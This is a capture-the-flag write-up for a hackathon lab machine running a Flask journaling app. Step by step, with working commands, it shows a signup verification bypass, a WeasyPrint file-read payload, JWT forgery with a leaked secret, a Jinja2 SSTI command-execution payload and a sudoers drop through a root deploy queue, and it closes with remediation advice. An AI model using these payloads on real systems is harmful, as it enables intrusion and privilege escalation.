# HackShield Graduate Hackathon 2026 — Argentina Qualifiers
# Machine: **buenos aires** — Write-up

| | |
|---|---|
| **Event** | HackShield Graduate Hackathon 2026 — Cybersecurity Qualifiers (Argentina) |
| **Category** | Offensive — Intermediate |
| **Target** | `10.8.0.100` |
| **Flags** | Local (130 pts) + Root (100 pts) = **230 pts** |
| **Result** | ✅ Fully pwned (230/230) |
| **Date** | 2026-12-09 |

---

## 0. Executive summary

`buenos aires` hosts **InkDrop**, a cloud journaling SPA (Flask + MongoDB + Redis behind nginx).
Full compromise was achieved by chaining six flaws:

1. **Email-verification bypass** via an undocumented `defer_verification` signup flag (found in the Android APK).
2. **Arbitrary file read** through server-side PDF export (WeasyPrint `<link rel="attachment">` LFI).
3. **JWT secret disclosure** by reading the app config with the LFI.
4. **Privilege escalation to admin** by forging a JWT (the admin check trusts the DB role of the token's `user_id`, not the JWT claim).
5. **Remote code execution** via Jinja2 **SSTI** in the admin template-preview endpoint → shell as `inkdrop`.
6. **Root** via a writable deploy queue consumed by a root `systemd` timer (`ink-deployer`), abusing the unrestricted `template` action to drop a `sudoers` file.

| Flag | Location | Value |
|---|---|---|
| **Local** | `/home/local.txt` | `flag_0678be8e_fadc_497d_8cc0_621bd09e84ee` |
| **Root** | `/root/proof.txt` | `flag_879ef0e6_483a_4952_96dc_2efddeafd7a6` |

---

## 1. Reconnaissance

### 1.1 Port scan

```bash
nmap -Pn -sS -p- --min-rate 2000 10.8.0.100
nmap -Pn -sV -sC -p22,80 10.8.0.100
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.20
80/tcp open  http    nginx 1.24.0 (Ubuntu)
```

### 1.2 ⚠ Infra note — VPN MTU

Large HTTP `GET` bodies stalled while `HEAD` worked and tiny `Range` requests succeeded — a classic VPN **MTU/MSS** problem on `tun0` (MTU 1500 too large for the tunnel). Fixed with:

```bash
sudo ip link set dev tun0 mtu 1300
```

### 1.3 Web content

The landing page (`http://10.8.0.100/`) is the InkDrop marketing site. It reveals:

- A virtual host: **`app.journal.secdojo`** (the actual app: `/login`, `/register`, `/api/v1/...`)
- An Android client: **`/downloads/InkDrop-v2.8.3.apk`**
- A public shared entry: `/shared/inkdrop-welcome-2024`

All requests to the app are made with a Host header:

```bash
curl -H "Host: app.journal.secdojo" http://10.8.0.100/...
```

The shared page calls `GET /api/v1/shared/<code>`, which leaks the creator's MongoDB `_id` and `plan`:

```json
{"creator":{"_id":"664a1f2e3b1c4d5e6f7a8b9c","full_name":"Marcus Webb","plan":"premium/admin"}, ...}
```

→ MongoDB backend + an admin user named **Marcus Webb**.

---

## 2. Initial foothold

### 2.1 APK analysis → `defer_verification`

```bash
unzip InkDrop-v2.8.3.apk -d extracted
strings extracted/classes.dex | grep -iE 'api|verif|staging|feature|admin'
```

Relevant strings:

```
/api/v1
defer_verification
email_verified
FEATURE_ADMIN_PANEL
API_BASE_STAGING  http://staging.journal.secdojo
```

### 2.2 Email-verification bypass

Normal signup requires email verification before login (`EMAIL_NOT_VERIFIED`). Passing the
APK-discovered flag `defer_verification: true` returns a valid session token immediately:

```bash
curl -s -H "Host: app.journal.secdojo" -H "Content-Type: application/json" \
  -X POST "http://10.8.0.100/api/v1/signup" \
  -d '{"email":"qa2_ba@secdojo.test","password":"Passw0rd!123","full_name":"QA2","defer_verification":true}'
```

```json
{"access_token":"eyJ...","user":{"email_verified":false, ...}}
```

→ Authenticated as a normal user (`role: user`).

---

## 3. Arbitrary file read (WeasyPrint LFI)

### 3.1 The vulnerability

The PDF export (`GET /api/v1/entries/<id>/export`) renders an entry's **HTML content** server-side.
The PDF `Producer` metadata is **`WeasyPrint 56.1`**, which resolves `file://` URLs. The reliable
primitive is the *attachment* feature: `<link rel="attachment" href="file://...">` embeds a local
file into the generated PDF, which can then be extracted.

### 3.2 Exploit

```bash
# create an entry whose content embeds the target file
curl -s -H "Host: app.journal.secdojo" -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" -X POST http://10.8.0.100/api/v1/entries \
  -d '{"title":"r","content":"<link rel=\"attachment\" href=\"file:///etc/passwd\">"}'

# export to PDF, then pull the embedded file out
curl -s -H "Host: app.journal.secdojo" -H "Authorization: Bearer $TOKEN" \
  "http://10.8.0.100/api/v1/entries/<ID>/export" -o out.pdf
pdfdetach -saveall -o ./att out.pdf
cat ./att/passwd
```

`/etc/passwd` confirmed arbitrary read as the web user. Interesting accounts:

```
ubuntu:x:1000:1000:...:/home/ubuntu:/bin/bash
inkdrop:x:999:988::/opt/inkdrop:/bin/bash
redis / mongodb present
```

`/proc/self/environ` + `/proc/self/cmdline` show the app runs as **`inkdrop`**:

```
USER=inkdrop  HOME=/opt/inkdrop
/opt/inkdrop/venv/bin/gunicorn -c /opt/inkdrop/gunicorn.conf.py app:app
```

> Helper used: [`exploits/lfi_read.sh`](exploits/lfi_read.sh) — read any remote path via this LFI.

### 3.3 Source & secret disclosure

Reading the source via LFI (`/opt/inkdrop/app.py`, `config/settings.json`, `routes/*.py`,
`services/token.py`) revealed the architecture and, critically, the JWT signing secret:

```json
// /opt/inkdrop/config/settings.json
"token_key": "KmWQIKSTaxi82INRbB2vxbSjj1krpCC9RXg+WijrnI4eNewXBq5Cb+Z9KXItiC5WhfxtoAONDyeCvKElbnh8xMJ11GI7yuDb4TOne/O88xmuBrBynrRn9CGKwMaEjd7uQBJIWQZZvf4fnNZDgiVCWna2BEXm3FGuMzZmDm9+9wE="
```

---

## 4. Privilege escalation to admin (JWT forge)

### 4.1 The logic flaw

`services/token.py`:

- Tokens are signed **HS256** with `token_key` → we can mint arbitrary tokens.
- `verify_token()` additionally requires the token's `hck` claim to exist in Redis (`session:<hck>`).
- **`require_admin()` reads the role from the MongoDB user document** referenced by the token's
  `user_id` — **not** from the JWT `role` claim:

```python
user = users_col.find_one({"_id": ObjectId(payload["user_id"])})
...
if user.get("role") != "admin":   # DB role, not JWT role
    return 403
```

### 4.2 Forging an admin token

Set `user_id` to the admin (Marcus Webb, `664a1f2e3b1c4d5e6f7a8b9c`) and reuse the **`hck` of our
own live session** (which is present in Redis):

```python
import jwt, time
TOKEN_KEY = "KmWQIK...9+9wE="
hck = "<hck decoded from our real token>"
now = int(time.time())
forged = {"user_id":"664a1f2e3b1c4d5e6f7a8b9c","role":"admin",
          "device_id":"unknown","hck":hck,"iat":now,"exp":now+3600}
print(jwt.encode(forged, TOKEN_KEY, algorithm="HS256"))
```

```bash
curl -s -H "Host: app.journal.secdojo" -H "Authorization: Bearer $ADMIN" \
  http://10.8.0.100/admin
# {"dashboard":{"total_users":6, ...}}  → admin confirmed
```

`/admin/users` confirms: `admin@inkdrop.secdojo` / Marcus Webb / `role: admin`.

---

## 5. Remote code execution (SSTI) → Local flag

### 5.1 The vulnerability

`routes/admin.py` → `POST /admin/template/preview` passes user input straight to Jinja2:

```python
rendered = render_template_string(template_str, **default_context)
```

### 5.2 Exploit

```bash
# proof
curl -s -H "Host: app.journal.secdojo" -H "Authorization: Bearer $ADMIN" \
  -H "Content-Type: application/json" -X POST http://10.8.0.100/admin/template/preview \
  -d '{"template":"RESULT={{7*7}}"}'
# {"rendered":"RESULT=49","status":"success"}

# RCE
curl -s ... -d '{"template":"{{ cycler.__init__.__globals__.os.popen(\"id\").read() }}"}'
# uid=999(inkdrop) gid=988(inkdrop) groups=988(inkdrop)
```

> Helper used: [`exploits/rce.sh`](exploits/rce.sh) — run any command as `inkdrop`.

### 5.3 Local flag

```bash
./exploits/rce.sh 'cat /home/local.txt'
# flag_0678be8e_fadc_497d_8cc0_621bd09e84ee
```

🚩 **Local flag (130 pts): `flag_0678be8e_fadc_497d_8cc0_621bd09e84ee`**

---

## 6. Privilege escalation to root → Root flag

### 6.1 Enumeration

- `sudo` requires a password; no exploitable SUID/capabilities.
- `/opt/inkdrop/deploy/` (writable by `inkdrop`) + `/opt/inkdrop/deploy/README.md` describe
  **`ink-deployer`**, a root `systemd` timer that processes YAML manifests dropped in
  `deploy/queue/` every 60s:

```
ExecStart=/usr/local/bin/ink-deployer     # runs as root
OnUnitActiveSec=60                          # ink-deployer.timer
```

Supported actions: `copy`, `template`, `restart` (allowlist), `chmod`.

### 6.2 Finding the usable action

- `copy` validates **both** src and dest → `copy path outside permitted directory` (dead end for `/etc`).
- Binary strings confirm there is **no `dest` restriction on the `template` action** — only `copy`
  has `"copy path outside permitted directory"` / `"copy source resolves outside deploy directory"`.

→ The **`template`** action allows writing an arbitrary root-owned file anywhere.

### 6.3 Exploit — drop a sudoers file

```bash
# payload template (static content is fine)
printf 'inkdrop ALL=(ALL) NOPASSWD: ALL\n' > /opt/inkdrop/deploy/templates/sudo.tmpl

# manifest
cat > /opt/inkdrop/deploy/queue/cfg.yaml <<'YAML'
name: "cfg"
version: "1.0.0"
actions:
  - type: template
    src: /opt/inkdrop/deploy/templates/sudo.tmpl
    dest: /etc/sudoers.d/zz_cfg
    vars:
      x: "y"
YAML
```

(Both files written through the SSTI RCE as `inkdrop`.) After the timer fires (~60s):

```bash
./exploits/rce.sh 'sudo -n -l'
#   (ALL) NOPASSWD: ALL
./exploits/rce.sh 'sudo -n id'
#   uid=0(root) gid=0(root) groups=0(root)
```

### 6.4 Root flag

```bash
./exploits/rce.sh 'sudo -n cat /root/proof.txt'
# flag_879ef0e6_483a_4952_96dc_2efddeafd7a6
```

🚩 **Root flag (100 pts): `flag_879ef0e6_483a_4952_96dc_2efddeafd7a6`**

---

## 7. Remediation

| # | Issue | Fix |
|---|---|---|
| 1 | `defer_verification` client-controlled flag bypasses email verification | Never let the client set trust state; ignore unknown signup fields; enforce verification server-side. |
| 2 | WeasyPrint renders `file://` and attachments from user HTML | Sanitize/strip `<link>`/`file://`/external refs; run the PDF renderer with a locked-down URL fetcher and no local-file access. |
| 3 | JWT secret stored in world-readable app config + LFI | Restrict file perms; rotate the key; isolate secrets (env/secret manager). |
| 4 | Admin check trusts DB role of an attacker-chosen `user_id` | Bind the session to the authenticated user; validate the `user_id`↔session mapping; don't accept arbitrary `user_id` from a forgeable token. |
| 5 | `render_template_string` on user input (SSTI) | Never render user-supplied templates; use a sandboxed engine or a fixed template with data-only context. |
| 6 | Root deploy agent consumes a user-writable queue; `template` action has no `dest` restriction | Make the queue root-only; restrict `dest` to an allowlist; drop privileges; validate manifests. |

---

## 8. Artifacts

```
buenos_aires/
├── WRITEUP.md               # this file
├── nmap/                    # allports.txt, services.txt
├── loot/
│   ├── FLAG_local.txt
│   ├── FLAG_root.txt
│   ├── index.html, login.html, shared_welcome.html
│   ├── token.txt, admin_token.txt
│   ├── apk/                 # InkDrop-v2.8.3.apk + extracted/
│   └── src/                 # looted app source (app.py, settings.json, routes/, services/token.py)
├── exploits/
│   ├── lfi_read.sh          # WeasyPrint attachment LFI → read any file
│   └── rce.sh               # admin SSTI → run any command (then sudo -n for root)
├── recon/
│   └── fetch.sh             # ranged-chunk downloader (MTU workaround)
└── notes/
    └── engagement.md
```
